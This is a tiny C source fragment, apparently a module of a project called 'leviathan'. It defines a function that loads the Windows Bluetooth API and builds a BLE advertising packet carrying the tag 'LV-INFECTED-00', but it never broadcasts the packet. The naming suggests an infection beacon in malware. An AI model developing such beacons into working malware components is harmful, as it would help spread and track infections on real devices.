#include "../include/leviathan.h"
void dv_ble(void){HMODULE bt=LoadLibraryA("BluetoothApis.dll");if(bt){u8 adv[31]={2,1,6,0x12,7};memcpy(adv+5,"LV-INFECTED-00",14);FreeLibrary(bt);}}
